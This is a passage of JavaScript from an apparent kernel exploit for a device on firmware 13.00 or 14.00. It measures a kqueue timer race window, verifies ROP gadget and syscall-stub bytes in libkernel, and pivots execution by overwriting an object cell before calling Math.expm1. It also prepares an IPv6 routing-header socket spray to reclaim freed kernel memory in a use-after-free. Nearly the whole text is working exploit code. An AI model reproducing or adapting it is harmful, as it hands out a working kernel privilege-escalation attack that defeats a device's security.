const sweepPoints = [
{ point: "LOW", count: count - SWEEP_DELTA },
{ point: "CENTER", count: count },
{ point: "HIGH", count: count + SWEEP_DELTA }
];
result.sweepCounts = sweepPoints.map(function (v) {
return { point: v.point, count: v.count };
});
let sequence = 0, fatalCleanup = false;
for (let pair = 0; pair < PAIRS && !fatalCleanup; pair++) {
const pointOrder = pair & 1
? sweepPoints.slice(0).reverse()
: sweepPoints.slice(0);
for (let pi = 0; pi < pointOrder.length
&& !fatalCleanup; pi++) {
const pointSpec = pointOrder[pi];
const modes = (pair + pi) & 1
? ["NEAR", "FAR"] : ["FAR", "NEAR"];
const pairSamples = {};
for (let m = 0; m < modes.length; m++) {
const sample = await runOne(modes[m],
sequence++, pair, pointSpec.point,
pointSpec.count);
result.samples.push(sample);
pairSamples[modes[m].toLowerCase()] = sample;
if (!sample.cleanupVerified
|| !sample.main
|| !sample.main.schedulingRestored
|| !sample.worker
|| !sample.worker.schedulingRestored) {
fatalCleanup = true;
break;
}
}
const far = pairSamples.far;
const near = pairSamples.near;
if (far && near) {
const pairValid = far.valid && near.valid
&& Number.isFinite(far.timingNs.total)
&& Number.isFinite(near.timingNs.total)
&& Number.isFinite(far.timingNs.tail)
&& Number.isFinite(near.timingNs.tail);
result.pairs.push({ point: pointSpec.point,
count: pointSpec.count, pair: pair,
order: modes, valid: pairValid,
excessTotalNs: pairValid
? near.timingNs.total
- far.timingNs.total : null,
excessTailNs: pairValid
? near.timingNs.tail
- far.timingNs.tail : null,
hit: false });
}
}
}
const pointStats = function (point) {
const pairs = result.pairs.filter(function (v) {
return v.point === point;
});
const valid = pairs.filter(function (v) {
return v.valid;
});
const totals = valid.map(function (v) {
return v.excessTotalNs;
});
const tails = valid.map(function (v) {
return v.excessTailNs;
});
const medianTotal = median(totals);
const medianTail = median(tails);
const madTotal = mad(totals);
const madTail = mad(tails);
const thresholdTotal = Number.isFinite(madTotal)
? Math.max(HIT_MIN_NS, 5 * madTotal) : null;
const thresholdTail = Number.isFinite(madTail)
? Math.max(HIT_MIN_NS, 5 * madTail) : null;
let hits = 0, positivePairs = 0;
valid.forEach(function (v) {
v.hit = Number.isFinite(thresholdTotal)
&& Number.isFinite(thresholdTail)
&& v.excessTotalNs > thresholdTotal
&& v.excessTailNs > thresholdTail;
if (v.hit) hits++;
if (v.excessTotalNs > 0
&& v.excessTailNs > 0)
positivePairs++;
});
const agreement = Number.isFinite(medianTotal)
&& Number.isFinite(medianTail)
? Math.abs(medianTotal - medianTail) : null;
const medianConsensus = Number.isFinite(medianTotal)
&& Number.isFinite(medianTail)
? (medianTotal + medianTail) / 2 : null;
const differential = !fatalCleanup
&& valid.length === PAIRS
&& positivePairs >= CENTER_MIN_POSITIVE_PAIRS
&& medianConsensus >= MEDIAN_MIN_NS
&& medianConsensus <= MEDIAN_MAX_NS
&& medianTotal >= CENTER_MAD_MULTIPLIER * madTotal
&& medianTail >= CENTER_MAD_MULTIPLIER * madTail
&& agreement <= MEDIAN_AGREEMENT_NS;
const edgeControlCompatible = !fatalCleanup
&& valid.length === PAIRS
&& positivePairs <= CONTROL_MAX_POSITIVE_PAIRS
&& Math.abs(medianTail) <= HIT_MIN_NS
&& Number.isFinite(medianTotal);
return { count: pairs.length ? pairs[0].count : null,
pairs: pairs.length, validPairs: valid.length,
hits: hits, positivePairs: positivePairs,
medianExcessTotalNs: medianTotal,
medianExcessTailNs: medianTail,
medianConsensusNs: medianConsensus,
madTotalNs: madTotal, madTailNs: madTail,
thresholdTotalNs: thresholdTotal,
thresholdTailNs: thresholdTail,
medianAgreementNs: agreement,
differential: differential,
edgeControlCompatible: edgeControlCompatible };
};
const lowStats = pointStats("LOW");
const centerStats = pointStats("CENTER");
const highStats = pointStats("HIGH");
const sweepComplete = !fatalCleanup
&& result.samples.length === PAIRS * 2 * 3
&& result.pairs.length === PAIRS * 3;
const centerTotalProminence =
centerStats.medianExcessTotalNs
- Math.max(lowStats.medianExcessTotalNs,
highStats.medianExcessTotalNs);
const centerTailProminence =
centerStats.medianExcessTailNs
- Math.max(lowStats.medianExcessTailNs,
highStats.medianExcessTailNs);
const windowEdge = sweepComplete
&& centerStats.differential
&& lowStats.edgeControlCompatible
&& highStats.edgeControlCompatible
&& centerTotalProminence
>= CENTER_TOTAL_PROMINENCE_NS
&& centerTailProminence
>= CENTER_TAIL_PROMINENCE_NS;
result.summary = { low: lowStats, center: centerStats,
high: highStats, pairsPerPoint: PAIRS,
minimumValidPairs: PAIRS,
minimumThresholdNs: HIT_MIN_NS,
madMultiplier: 5,
centerMinimumPositivePairs:
CENTER_MIN_POSITIVE_PAIRS,
controlMaximumPositivePairs:
CONTROL_MAX_POSITIVE_PAIRS,
centerMadMultiplier: CENTER_MAD_MULTIPLIER,
controlTailMedianAbsLimitNs: HIT_MIN_NS,
acceptedCenterMedianRangeNs: [MEDIAN_MIN_NS,
MEDIAN_MAX_NS],
centerMedianAgreementLimitNs:
MEDIAN_AGREEMENT_NS,
centerTotalProminenceNs: centerTotalProminence,
centerTailProminenceNs: centerTailProminence,
requiredCenterTotalProminenceNs:
CENTER_TOTAL_PROMINENCE_NS,
requiredCenterTailProminenceNs:
CENTER_TAIL_PROMINENCE_NS };
result.countSweepPerformed = sweepComplete;
result.kernelTimingInterleavingMeasured =
result.samples.some(function (v) { return v.valid; });
result.waitWindowDifferentialAtCenter =
centerStats.differential;
result.countSweepHump = false;
result.countSweepWindowEdge = windowEdge;
result.flag8WaitEvidence = windowEdge;
result.flag8WaitEvidenceIsIndirect = true;
result.centerCandidateWithoutWindowEdge =
centerStats.differential && !windowEdge;
result.cleanupVerified = !result.cleanupDeferred
&& sweepComplete
&& result.samples.every(function (v) {
return v.cleanupVerified;
});
result.passed = windowEdge && result.cleanupVerified
&& !result.powerCycleRequired;
result.stage = result.passed
? "indirect-asymmetric-wait-window-edge-evidence"
: (fatalCleanup
? "cleanup-or-scheduling-unknown"
: (centerStats.differential
? "center-differential-without-window-edge"
: "no-repeatable-wait-window-differential"));
if (result.passed) {
hrtVerifiedA5WaitWindow = {
proof: PROOF, firmware: key,
layoutVersion: HRT_A5_CENTER_LAYOUT_VERSION,
count: count, coreMain: coreMain,
coreWorker: coreWorker,
deadlineNs: nearDeadline.ns,
pairsPerSweepPoint: PAIRS,
windowEvidenceVersion:
HRT_A5_WAIT_EVIDENCE_VERSION,
countSweepWindowEdge: true,
cleanupVerified: true,
schedulingRestored: true,
readyForA5OneShot: true,
verifiedAtMs: Date.now()
};
}
result.attestation = hrtVerifiedA5WaitWindow;
} catch (e) {
result.stage = result.stage || "exception";
result.error = (e && e.message) ? e.message : String(e);
} finally {
hrtA5WaitWindowActive = false;
hrtA4TransactionActive = false;
}
result.heldKqs = hrtDeferredKqs.slice(0);
return result;
};
const hrtA5PendingSignalWriteProof = async function (
token, count, coreMain, coreWorker) {
const PROOF = "HRT-A5-PENDING-SIGNAL-UAF-WITNESS";
const ACCEPT = "ONE-A5-PENDING-WRITE";
const ACCEPT_UNATTESTED_RISK = "ONE-A5-UNATTESTED-RISK";
const EVFILT_HRT = -15, EVFILT_USER = -11;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_DISABLE = 0x0008, EV_ONESHOT = 0x0010;
const EV_CLEAR = 0x0020, EV_ERROR = 0x4000;
const NOTE_FFCOPY = 0xc0000000;
const NOTE_TRIGGER = 0x01000000;
const SIGWINCH = 28, SIGWINCH_MASK = 0x08000000;
const EINTR = 4;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const AF_INET6_A5 = 28, SOCK_DGRAM_A5 = 2;
const IPPROTO_IPV6_A5 = 41, IPV6_RTHDR_A5 = 51;
const IPV6_2292PKTOPTIONS_A5 = 25;
const IPV6_TCLASS_A5 = 61;
const PHASE_CAPACITY = 128, PHASE_SOCKETS = 256;
const TOTAL_SOCKETS = PHASE_SOCKETS;
const PHASE_SET_CALLS = 256 + 128 + 127;
const PHASE_CLEAR_CALLS = 256 + 127;
const PHASE_CALLS = PHASE_SET_CALLS + PHASE_CLEAR_CALLS;
const RTHDR_LEN = 72;
const CMSG_HDR_LEN = 16;
const RTHDR_CMSG_LEN = CMSG_HDR_LEN + RTHDR_LEN;
const HRT2_DEADLINE_SECONDS = 30;
const A5_WITNESS_OBSERVE_MS = 2000;
const KNOTE_CAPACITY = 128, KNOTE_BOUNDARIES = 3;
const KNOTE_TAIL = 125, KNOTE_PROBE_MAX = 768;
const RC_SENTINEL = 0x7f7f7f7f;
const READY = 0x41355244, DONE = 0x4135444e;
const ABORT = 0x41354142, EVENT_OK = 0x41354556;
const MAIN_SUCCESS = 0x53554343, MAIN_ABORT = 0x41425254;
const MAIN_ENTERED = 0x4d41494e;
const MAIN_RETURNED = 0x5245544e;
const CANARY0 = 0xa5a5f17e, CANARY1 = 0x39d2a5a5;
const WORKER_RTP = 0x101;
count = count === undefined ? 832 : (count | 0);
coreMain = coreMain === undefined ? 6 : (coreMain | 0);
coreWorker = coreWorker === undefined ? 7 : (coreWorker | 0);
const nearDeadline = hrtA5NearDeadline;
const strictTokenMatched = token === ACCEPT;
const explicitRiskOverride =
token === ACCEPT_UNATTESTED_RISK;
const result = {
proof: PROOF, firmware: key, passed: false,
stage: null, error: null, riskFired: false,
oneShot: true,
acceptanceTokenMatched:
strictTokenMatched || explicitRiskOverride,
strictAcceptanceTokenMatched: strictTokenMatched,
explicitRiskTokenMatched: explicitRiskOverride,
strictC0Passed: false,
explicitRiskOverride: explicitRiskOverride,
transactionExact: false,
queryTransportHealthy: false,
telemetryVersion: "main-dispatch-lifecycle-v1",
gateMetadata: null, evidenceMetadata: null,
count: count, coreMain: coreMain,
coreWorker: coreWorker,
nearDeadlineNs: nearDeadline.ns,
layoutVersion: HRT_A5_CENTER_LAYOUT_VERSION,
c0AttestsPrefixOnly: true,
suffixLayoutVersion:
"delete-user1-user2-hrt2-oneshot-final-v2",
destructiveWorkAttempted: false,
uafAttempted: false, reclaimAttempted: false,
kernelWriteAttempted: false,
arbitraryReadWriteProven: false,
claim: "no arbitrary R/W claim; witness attribution only",
signal: "SIGWINCH", caughtHandlerInstalled: false,
signalDeliveryDirectlyObserved: false,
signalUnblocked: false, saRestart: false,
socketsRequested: TOTAL_SOCKETS,
phaseSocketsRequested: PHASE_SOCKETS,
allocatorStrategy:
"same-core malloc-128 LIFO from old HRT h into HRT2 h",
allocatorTargetHandoff:
"conditional LIFO: HRT2 h is the first common malloc-128 allocation after old h free",
sprayProtocolPreflight: null,
allocatorReclaimDeterministic: false,
allocatorPhaseCapacity: PHASE_CAPACITY,
allocatorPhaseWord:
"A256/F256/A128/F127/A127; memcmp-894-zero; direct-dispatch",
knoteStrategy:
"third exact 128/128 refill cadence + tail125 + stock close",
knoteNoInterferenceAssumption:
"empirically gated by exact cadence; not exclusive cache ownership proof",
cleanupVerified: false, cleanupDeferred: false,
powerCycleRequired: false, handlerHeld: false,
heldKqs: [], heldFds: []
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (!strictTokenMatched && !explicitRiskOverride)
return reject("acceptance-token-required");
if (key !== "13.00" && key !== "14.00")
return reject("fw13.00-or-fw14.00-only");
if (count !== 832 || coreMain !== 6)
return reject("fixed-knote-layout-required", {
count: 832, coreMain: 6 });
if (hrtA5PendingSignalWriteAttempted)
return reject("already-attempted-one-shot");
if (hrtA5WaitWindowActive || hrtA4TransactionActive
|| hrtPinnedPhaseActive)
return reject("timing-transaction-active");
if (hrtPinnedPhaseUnknown)
return reject("prior-worker-task-unknown");
if (hrtDeferredState || hrtDeferredKqs.length
|| hrtDeferredFds.length)
return reject("deferred-kernel-state-present", {
kqs: hrtDeferredKqs.slice(0),
fds: hrtDeferredFds.slice(0) });
if (!workerWired || typeof rpc !== "function")
return reject("worker");
if (!G.POP_R8_RET || !G.POP_R9_RET)
return reject("six-argument-gadgets");
const gate = hrtVerifiedA5WaitWindow;
const gateAgeMs = gate ? Date.now() - gate.verifiedAtMs : null;
const strictC0Passed = !!gate
&& gate.firmware === key
&& gate.layoutVersion
=== HRT_A5_CENTER_LAYOUT_VERSION
&& gate.count === count
&& gate.coreMain === coreMain
&& gate.coreWorker === coreWorker
&& gate.deadlineNs === nearDeadline.ns
&& gate.windowEvidenceVersion
=== HRT_A5_WAIT_EVIDENCE_VERSION
&& gate.countSweepWindowEdge === true
&& gate.cleanupVerified === true
&& gate.schedulingRestored === true
&& gate.readyForA5OneShot === true
&& gateAgeMs >= 0
&& gateAgeMs <= HRT_A5_WAIT_GATE_TTL_MS;
result.strictC0Passed = strictC0Passed;
result.gateMetadata = {
selectedPath: explicitRiskOverride
? "explicit-unattested-risk" : "strict-c0",
strictPredicatePassed: strictC0Passed,
freshC0PredicateBypassed: explicitRiskOverride,
gateAgeRecheckBypassed: false,
candidatePresent: !!gate,
candidateAgeMs: gateAgeMs,
ttlMs: HRT_A5_WAIT_GATE_TTL_MS,
requiredLayoutVersion:
HRT_A5_CENTER_LAYOUT_VERSION,
requiredWindowEvidenceVersion:
HRT_A5_WAIT_EVIDENCE_VERSION,
requiredCount: count,
requiredCoreMain: coreMain,
requiredCoreWorker: coreWorker,
requiredDeadlineNs: nearDeadline.ns
};
const strictEvidenceUsed = strictTokenMatched
&& strictC0Passed;
result.evidenceMetadata = {
used: strictEvidenceUsed,
status: strictEvidenceUsed
? "fresh-c0-asymmetric-window-edge"
: (explicitRiskOverride
? "not-used-explicit-risk"
: "missing-or-invalid-fresh-c0"),
proof: strictEvidenceUsed ? gate.proof : null,
layoutVersion: strictEvidenceUsed
? gate.layoutVersion : null,
windowEvidenceVersion: strictEvidenceUsed
? gate.windowEvidenceVersion : null,
countSweepWindowEdge: strictEvidenceUsed
? gate.countSweepWindowEdge : false,
cleanupVerified: strictEvidenceUsed
? gate.cleanupVerified : false,
schedulingRestored: strictEvidenceUsed
? gate.schedulingRestored : false
};
if (!strictC0Passed && !explicitRiskOverride)
return reject("fresh-c0-attestation-required", {
requested: { count: count, coreMain: coreMain,
coreWorker: coreWorker,
layoutVersion: HRT_A5_CENTER_LAYOUT_VERSION,
windowEvidenceVersion:
HRT_A5_WAIT_EVIDENCE_VERSION,
ttlMs: HRT_A5_WAIT_GATE_TTL_MS },
verified: gate, ageMs: gateAgeMs });
if (strictTokenMatched)
hrtVerifiedA5WaitWindow = null;
const requiredStubs = [SYS.kqueue, SYS.kevent, SYS.close,
SYS.thr_self, SYS.thr_kill, SYS.sigaction,
SYS.sigprocmask, SYS.socket, SYS.setsockopt,
SYS.getsockopt, SYS.nanosleep, SYS.cpuset_getaffinity,
SYS.cpuset_setaffinity, SYS.rtprio_thread];
for (let i = 0; i < requiredStubs.length; i++)
if (!stubAddr.has(requiredStubs[i]))
return reject("syscall-stub", requiredStubs[i]);
const memcmpTarget = hrtVerifiedMemcmpTarget();
if (!memcmpTarget) return reject("memcmp-signature");
const T = {
popRax: g(off.wk_POP_RAX_RET),
popRcx: g(off.wk_POP_RCX_RET),
popRdx: g(off.wk_POP_RDX_RET),
popRdi: g(off.wk_POP_RDI_RET),
popRsi: g(off.wk_POP_RSI_RET),
popRsp: g(0x6f017),
store: g(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
leave: g(off.wk_LEAVE_RET),
add: g(0x80f67), cmove: g(0x91fae),
pushRax: g(0x58dd3), cpuid: g(0x4af150),
rdtsc: libkernelBase.add32(
fwk === "14.00" ? 0x24f70 : 0x5190),
ret: g(off.wk_POP_RAX_RET).add32(1)
};
const bytesAt = function (addr, expected) {
try {
for (let i = 0; i < expected.length; i++)
if ((p.read1(addr.add32(i)) & 0xff)
!== expected[i]) return false;
return true;
} catch (_) { return false; }
};
const stubBytes = function (num) {
return [0x48,0xc7,0xc0,num & 0xff,(num >>> 8) & 0xff,
(num >>> 16) & 0xff,(num >>> 24) & 0xff,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3];
};
const gadgetGates = [
[T.popRax,[0x58,0xc3]], [T.popRcx,[0x59,0xc3]],
[T.popRdx,[0x5a,0xc3]], [T.popRdi,[0x5f,0xc3]],
[T.popRsi,[0x5e,0xc3]], [T.popRsp,[0x5c,0xc3]],
[G.POP_R8_RET,[0x47,0x58,0xc3]],
[G.POP_R9_RET,[0x47,0x59,0xc3]],
[T.store,[0x48,0x89,0x07,0xc3]],
[T.leave,[0xc9,0xc3]], [T.add,[0x48,0x01,0xc8,0xc3]],
[T.cmove,[0x48,0x0f,0x44,0xc1,0xc3]],
[T.pushRax,[0x50,0xc3]], [T.ret,[0xc3]],
[T.cpuid,[0x53,0x89,0xf1,0x89,0xf8,0x0f,0xa2,0x89,
0xc9,0x48,0xc1,0xe2,0x20,0x48,0xc1,0xe3,0x20,
0x89,0xc0,0x48,0x09,0xca,0x48,0x09,0xd8,0x5b,0xc3]],
[T.rdtsc,[0x0f,0x31,0x89,0xc0,0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0,0xc3]]
];
for (let i = 0; i < gadgetGates.length; i++)
if (!bytesAt(gadgetGates[i][0], gadgetGates[i][1]))
return reject("runtime-gadget-byte-gate", i);
for (let i = 0; i < requiredStubs.length; i++)
if (!bytesAt(stubAddr.get(requiredStubs[i]),
stubBytes(requiredStubs[i])))
return reject("runtime-stub-byte-gate",
requiredStubs[i]);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
return { returned: true, rc: rc,
errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const readI32 = function (a) {
try { return a.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const bytesEqual = function (a, b, n) {
try {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
} catch (_) { return false; }
};
const bytesHex = function (a, n) {
try {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
} catch (_) { return "<unreadable>"; }
};
const readQword = function (a) {
return { lo: a.dv.getUint32(0, true) >>> 0,
hi: a.dv.getUint32(4, true) >>> 0 };
};
const u64Cmp = function (a, b) {
if ((a.hi >>> 0) !== (b.hi >>> 0))
return (a.hi >>> 0) < (b.hi >>> 0) ? -1 : 1;
if ((a.lo >>> 0) === (b.lo >>> 0)) return 0;
return (a.lo >>> 0) < (b.lo >>> 0) ? -1 : 1;
};
const waitTask = async function (task, ms) {
let done = false, value = null;
if (!task) return { done: true, value: null };
await Promise.race([
Promise.resolve(task).then(function (v) {
done = true; value = v;
}, function (e) {
done = true; value = { error: String(e) };
}),
new Promise(function (resolve) {
setTimeout(resolve, ms);
})
]);
return { done: done, value: value };
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const branchSuffix = function (delta, yesStart, noStart) {
return [T.popRcx, delta, T.add,
T.popRax, T.popRdx, T.popRcx, T.popRsp,
T.cmove, T.pushRax, yesStart, T.popRsp, noStart];
};
const appendTsc = function (b, dst) {
return b.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(dst.addr);
};
const setUserKev = function (b, at, ident, flags, fflags,
data, udata) {
put(b.dv, at, ident);
b.dv.setInt16(at + 8, EVFILT_USER, true);
b.dv.setUint16(at + 10, flags >>> 0, true);
b.dv.setUint32(at + 12, fflags >>> 0, true);
put(b.dv, at + 16, data || 0);
put(b.dv, at + 24, udata || 0);
};
const setHrtKev = function (b, at, ident, flags, data,
udata) {
put(b.dv, at, ident);
b.dv.setInt16(at + 8, EVFILT_HRT, true);
b.dv.setUint16(at + 10, flags >>> 0, true);
b.dv.setUint32(at + 12, 0, true);
if (data) put(b.dv, at + 16, data);
put(b.dv, at + 24, udata || 0);
};
const userEventMatches = function (b, at, ident, udata) {
try {
return (b.dv.getUint32(at, true) >>> 0)
=== (ident >>> 0)
&& b.dv.getUint32(at + 4, true) === 0
&& b.dv.getInt16(at + 8, true) === EVFILT_USER
&& !(b.dv.getUint16(at + 10, true) & EV_ERROR)
&& (b.dv.getUint32(at + 24, true) >>> 0)
=== (udata >>> 0)
&& b.dv.getUint32(at + 28, true) === 0;
} catch (_) { return false; }
};
const hrtEventMatches = function (b, at, ident, udata) {
try {
return (b.dv.getUint32(at, true) >>> 0)
=== (ident >>> 0)
&& b.dv.getUint32(at + 4, true) === 0
&& b.dv.getInt16(at + 8, true) === EVFILT_HRT
&& !(b.dv.getUint16(at + 10, true) & EV_ERROR)
&& (b.dv.getUint32(at + 24, true) >>> 0)
=== (udata >>> 0)
&& b.dv.getUint32(at + 28, true) === 0;
} catch (_) { return false; }
};
const eventDataIsOne = function (b, at) {
try {
return b.dv.getUint32(at + 16, true) === 1
&& b.dv.getUint32(at + 20, true) === 0;
} catch (_) { return false; }
};
const qwordDelta = function (after, before) {
let lo = (after.lo - before.lo) >>> 0;
const borrow = (after.lo >>> 0) < (before.lo >>> 0)
? 1 : 0;
const hi = (after.hi - before.hi - borrow) >>> 0;
if (hi > 0x1fffff) return null;
return hi * 4294967296 + lo;
};
const median = function (values) {
if (!values.length) return null;
const a = values.slice(0).sort(function (x, y) {
return x - y;
});
const m = a.length >> 1;
return a.length & 1 ? a[m]
: (a[m - 1] + a[m]) / 2;
};
const percentile = function (values, fraction) {
if (!values.length) return null;
const a = values.slice(0).sort(function (x, y) {
return x - y;
});
return a[Math.max(0, Math.min(a.length - 1,
Math.floor((a.length - 1) * fraction)))];
};
const mainSavedMask = alloc(0x10), mainSavedPrio = alloc(8);
const mainOneMask = alloc(0x10), mainWorkPrio = alloc(8);
const mainCheckMask = alloc(0x10), mainCheckPrio = alloc(8);
const mainNativeMask = alloc(0x10), mainNativePrio = alloc(8);
const workerSavedMask = alloc(0x10), workerSavedPrio = alloc(8);
const workerOneMask = alloc(0x10), workerWorkPrio = alloc(8);
const workerCheckMask = alloc(0x10), workerCheckPrio = alloc(8);
const workerRestoredMask = alloc(0x10);
const workerRestoredPrio = alloc(8);
const workerReadMaskRc = alloc(8), workerReadPrioRc = alloc(8);
const workerReadDone = alloc(8), tid = alloc(8);
const sa = alloc(0x20), oldSa = alloc(0x20);
const verifySa = alloc(0x20), maskBefore = alloc(0x10);
const maskInstalled = alloc(0x10), maskAfter = alloc(0x10);
const setup = alloc(0x80);
const nchanges = count + 8;
const changes = alloc(nchanges * 0x20 + 0x10);
const bt = alloc(0x10), bt2 = alloc(0x10);
const queryOut = alloc(8 * 0x20);
const zeroTimeout = alloc(0x10), workerTimeout = alloc(0x10);
const drainReq = alloc(0x10), drainRem = alloc(0x10);
const workerGateOut = alloc(0x20);
const workerGateExpected = alloc(0x20);
const workerPostOut = alloc(0x20);
const rthdr = alloc(RTHDR_LEN);
const rthdrCmsg = alloc(RTHDR_CMSG_LEN);
const readback = alloc(RTHDR_LEN);
const readbackLen = alloc(8);
const tclass = alloc(8);
const phaseRc = alloc(PHASE_CALLS * 8);
const phaseZero = alloc(PHASE_CALLS * 8);
const phaseCmpRc = alloc(8);
const phasePassed = alloc(8), riskReached = alloc(8);
const workerReady = alloc(8), workerPinDone = alloc(8);
const workerDone = alloc(8), workerAbort = alloc(8);
const workerEventOk = alloc(8);
const workerWaitRc = alloc(8), workerCmpRc = alloc(8);
const workerKillRc = alloc(8), workerPollRc = alloc(8);
const workerPreKillTsc = alloc(8);
const workerPostKillTsc = alloc(8);
const workerPostPollTsc = alloc(8);
const mainPreTsc = alloc(8);
const mainDispatchEnterTsc = alloc(8);
const mainCriticalReturnTsc = alloc(8);
const mainReturnTsc = alloc(8);
const mainRc = alloc(8), mainPath = alloc(8);
const mainRestoreDone = alloc(8);
const mainEnteredMarker = alloc(8);
const mainReturnedMarker = alloc(8);
const mainReturnedZero = alloc(8);
const workerSawNotReturnedPreKillRc = alloc(8);
const workerSawNotReturnedPostKillRc = alloc(8);
const knoteProbeChange = alloc(0x30);
const knoteProbeBefore = alloc(8);
const knoteProbeAfter = alloc(8);
const knoteProbeRc = alloc(8);
const stockChange = alloc(0x20);
const knoteTailChanges = alloc(KNOTE_TAIL * 0x20 + 0x10);
const knoteTailStatus = alloc((KNOTE_TAIL + 1) * 8 + 0x10);
const knoteTailZero = alloc((KNOTE_TAIL + 1) * 8);
const knoteTailCmpRc = alloc(8);
const knoteTailEntered = alloc(8);
const stockCloseMarker = alloc(8);
const workerPinRc = alloc(8), workerPrioRc = alloc(8);
const workerPinCheckRc = alloc(8);
const workerPrioCheckRc = alloc(8);
const workerRestoreRc = alloc(8);
const workerRestorePrioRc = alloc(8);
const workerRestoreCheckRc = alloc(8);
const workerRestorePrioCheckRc = alloc(8);
const mainRestoreRc = alloc(8), mainRestorePrioRc = alloc(8);
const mainRestoreCheckRc = alloc(8);
const mainRestorePrioCheckRc = alloc(8);
const all = [mainSavedMask, mainSavedPrio, mainOneMask,
mainWorkPrio, mainCheckMask, mainCheckPrio,
mainNativeMask, mainNativePrio, workerSavedMask,
workerSavedPrio, workerOneMask, workerWorkPrio,
workerCheckMask, workerCheckPrio, workerRestoredMask,
workerRestoredPrio, workerReadMaskRc, workerReadPrioRc,
workerReadDone, tid, sa, oldSa, verifySa, maskBefore,
maskInstalled, maskAfter, setup, changes, bt, bt2,
queryOut,
zeroTimeout, workerTimeout, drainReq, drainRem,
workerGateOut,
workerGateExpected, workerPostOut, rthdr, rthdrCmsg,
readback, tclass, phaseRc, phaseZero, phaseCmpRc,
phasePassed, riskReached,
readbackLen, workerReady, workerPinDone, workerDone,
workerAbort, workerEventOk, workerWaitRc, workerCmpRc,
workerKillRc, workerPollRc, workerPreKillTsc,
workerPostKillTsc, workerPostPollTsc, mainPreTsc,
mainDispatchEnterTsc,
mainCriticalReturnTsc, mainReturnTsc,
mainRc, mainPath, mainRestoreDone, mainEnteredMarker,
mainReturnedMarker, mainReturnedZero,
workerSawNotReturnedPreKillRc,
workerSawNotReturnedPostKillRc,
knoteProbeChange, knoteProbeBefore, knoteProbeAfter,
knoteProbeRc, stockChange, knoteTailChanges,
knoteTailStatus, knoteTailZero, knoteTailCmpRc,
knoteTailEntered, stockCloseMarker,
workerPinRc, workerPrioRc, workerPinCheckRc,
workerPrioCheckRc, workerRestoreRc,
workerRestorePrioRc, workerRestoreCheckRc,
workerRestorePrioCheckRc, mainRestoreRc,
mainRestorePrioRc, mainRestoreCheckRc,
mainRestorePrioCheckRc];
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
[workerReadMaskRc, workerReadPrioRc, workerWaitRc,
workerCmpRc, workerKillRc, workerPollRc, mainRc,
workerPinRc, workerPrioRc, workerPinCheckRc,
workerPrioCheckRc, workerRestoreRc,
workerRestorePrioRc, workerRestoreCheckRc,
workerRestorePrioCheckRc, mainRestoreRc,
mainRestorePrioRc, mainRestoreCheckRc,
mainRestorePrioCheckRc, phaseCmpRc, knoteProbeRc,
knoteTailCmpRc, workerSawNotReturnedPreKillRc,
workerSawNotReturnedPostKillRc]
.forEach(function (a) {
a.dv.setUint32(0, RC_SENTINEL, true);
});
for (let i = 0; i < PHASE_CALLS; i++)
phaseRc.dv.setUint32(i * 8, RC_SENTINEL, true);
for (let i = 0; i <= KNOTE_TAIL; i++)
knoteTailStatus.dv.setUint32(i * 8,
RC_SENTINEL, true);
knoteTailChanges.dv.setUint32(KNOTE_TAIL * 0x20,
CANARY0, true);
knoteTailChanges.dv.setUint32(KNOTE_TAIL * 0x20 + 4,
CANARY1, true);
knoteTailChanges.dv.setUint32(KNOTE_TAIL * 0x20 + 8,
(CANARY0 ^ 0xffffffff) >>> 0, true);
knoteTailChanges.dv.setUint32(KNOTE_TAIL * 0x20 + 12,
(CANARY1 ^ 0xffffffff) >>> 0, true);
knoteTailStatus.dv.setUint32((KNOTE_TAIL + 1) * 8,
CANARY0, true);
knoteTailStatus.dv.setUint32((KNOTE_TAIL + 1) * 8 + 4,
CANARY1, true);
knoteTailStatus.dv.setUint32((KNOTE_TAIL + 1) * 8 + 8,
(CANARY0 ^ 0xffffffff) >>> 0, true);
knoteTailStatus.dv.setUint32((KNOTE_TAIL + 1) * 8 + 12,
(CANARY1 ^ 0xffffffff) >>> 0, true);
knoteProbeChange.dv.setUint32(0x20, CANARY0, true);
knoteProbeChange.dv.setUint32(0x24, CANARY1, true);
knoteProbeChange.dv.setUint32(0x28,
(CANARY0 ^ CANARY1) >>> 0, true);
put(sa.dv, 0, T.ret);
sa.dv.setUint32(8, 0, true);
workerTimeout.dv.setUint32(0, 2, true);
drainReq.dv.setUint32(8, 2000000, true);
bt.dv.setUint32(8, nearDeadline.lo, true);
bt.dv.setUint32(12, nearDeadline.hi, true);
bt2.dv.setUint32(0, HRT2_DEADLINE_SECONDS, true);
rthdr.dv.setUint8(1, 8);
rthdr.dv.setUint8(2, 0);
rthdr.dv.setUint8(3, 4);
for (let o = 8; o + 4 <= RTHDR_LEN; o += 4)
rthdr.dv.setUint32(o, 0x51525354, true);
tclass.dv.setInt32(0, 0, true);
rthdrCmsg.dv.setUint32(0, RTHDR_CMSG_LEN, true);
rthdrCmsg.dv.setInt32(4, IPPROTO_IPV6_A5, true);
rthdrCmsg.dv.setInt32(8, IPV6_RTHDR_A5, true);
rthdrCmsg.dv.setUint32(12, 0, true);
rthdrCmsg.u8.set(rthdr.u8, CMSG_HDR_LEN);
const HRT_ID = 0x41355001, GATE_ID = 0x41355002;
